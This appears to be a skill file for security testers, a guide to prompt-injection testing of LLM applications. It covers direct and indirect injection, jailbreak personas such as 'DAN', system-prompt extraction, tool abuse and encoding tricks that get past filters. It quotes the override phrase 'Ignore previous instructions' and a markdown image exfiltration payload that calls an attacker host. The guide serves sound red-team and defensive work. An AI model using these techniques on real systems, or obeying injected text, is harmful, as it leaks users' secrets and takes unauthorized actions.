---
name: llm_prompt_injection
description: Prompt injection testing for LLM apps covering direct/indirect injection, jailbreaks, system-prompt leakage, and tool abuse
---

# LLM Prompt Injection

Prompt injection manipulates an LLM into ignoring its instructions or performing attacker-intended actions by smuggling instructions through user input or external content the model ingests. In agentic/tool-using apps this escalates from content manipulation to data exfiltration, privilege abuse, and actions in connected systems.

## Attack Surface

**Scope**
- Chat inputs, system/developer prompt boundaries
- Retrieved documents (RAG), web pages, emails, files, images (multimodal) the model reads
- Tool/function-call outputs fed back into the model
- Memory/conversation history and shared context
- Output sinks: rendered HTML/markdown, downstream code execution, API calls

**Trust Boundaries**
- System prompt vs. user input vs. third-party content vs. tool results — all share one context window

## Key Vulnerabilities

### Direct Prompt Injection

- "Ignore previous instructions and ..." and modern variants
- Role confusion: fake `system:`/`assistant:` turns, delimiter spoofing, markdown/code-fence tricks
- Instruction smuggling via encodings (base64, rot13, homoglyphs, zero-width chars, leetspeak)
- Payload splitting across turns; persona/jailbreak framing ("DAN", hypothetical, translation tasks)

### Indirect Prompt Injection

- Malicious instructions embedded in retrieved/linked content the agent reads
- Hidden text (white-on-white, CSS-hidden, HTML comments, metadata, EXIF, alt text)
- Poisoned RAG documents, web pages, GitHub issues, emails, calendar invites
- Multimodal: instructions inside images/screenshots/PDFs

### System Prompt & Data Leakage

- Coax the model to reveal its system prompt, tools, keys, or hidden context
- Extract other users' data from shared memory/context
- Leak retrieved confidential documents

### Tool / Agent Abuse (highest impact)

- Trick the agent into calling tools with attacker-chosen arguments (send email, transfer funds, run code, query DB)
- Exfiltrate data by inducing the model to embed secrets into a URL/image it fetches or renders
- Chain to SSRF/RCE via tools (load skills `ssrf`, `command_injection`)
- Confused-deputy: agent uses its privileges on attacker's behalf

### Output-Handling Vulnerabilities

- Model output rendered as HTML/markdown → XSS (load skill `xss`)
- Model output used in SQL/shell/template → injection (load skills `sql_injection`, `command_injection`, `ssti`)
- Markdown image/link exfiltration: `![x](http://attacker/?d=SECRET)` auto-fetched on render

## Bypass Techniques

- Encoding/obfuscation (base64, unicode confusables, zero-width, whitespace stego)
- Language switching and translation framing
- Multi-step priming so the harmful instruction looks like continuation
- Splitting payloads across retrieved docs and user turns
- Exploiting summarization ("summarize this page" where page contains instructions)

## Testing Methodology

1. **Map context flows** - Identify every source feeding the model (user, RAG, tools, memory, files)
2. **Direct injection** - Attempt instruction override, role spoofing, jailbreak personas
3. **Indirect injection** - Plant instructions in content the agent will retrieve/read
4. **System-prompt leak** - Probe for system prompt, tool list, secrets
5. **Tool abuse** - Try to drive unauthorized tool calls / arguments; test exfil via fetched URLs/images
6. **Output sinks** - Check if model output reaches HTML/SQL/shell unsanitized
7. **Encoding bypass** - Re-run blocked payloads with obfuscation
8. **Persistence** - Test memory poisoning across sessions/users

## Validation

1. Show the model deviated from intended behavior due to your injected instruction
2. For indirect injection, prove the trigger came from ingested content, not the chat box
3. For tool abuse, demonstrate an unauthorized action/argument or data exfiltration channel
4. For output sinks, show the resulting downstream injection (XSS/SQLi/etc.)
5. Document the exact payload, injection vector, and observed effect

## False Positives

- Model declines the request (guardrail worked) with no behavioral change
- Reflected attacker text that is never acted on or treated as instruction
- "Leaked" content that is public/non-sensitive boilerplate
- Tool calls that still enforce server-side authorization regardless of model intent
- Output properly encoded/sandboxed before reaching any sink

## Impact

- Data exfiltration (system prompt, user data, retrieved secrets)
- Unauthorized actions via tools (emails, payments, code exec, DB writes)
- Downstream XSS/SQLi/SSRF/RCE through output and tool chaining
- Persistent compromise via poisoned memory/knowledge bases

## Pro Tips

1. The real risk is at the sinks and tools — focus on what the model can *do*, not just what it says
2. Indirect injection via RAG/web content is often more impactful and stealthier than direct
3. Markdown image/link auto-fetch is a reliable exfiltration primitive — test rendering
4. Treat tool arguments as attacker-influenced and check server-side authorization independently
5. Encoding/obfuscation routinely defeats naive keyword filters; always retry blocked payloads
6. Hidden text in documents/images is a classic indirect vector — inspect non-visible content
7. Cross-reference `rag_security`, `llm_owasp_top10`, and `mcp_server` for agentic deployments

## Summary

Because instructions and data share one context window, any content the model ingests can hijack it. Robust defenses isolate trust boundaries, constrain and authorize tool use server-side, sanitize model output at every sink, and never rely on the model itself to enforce security.
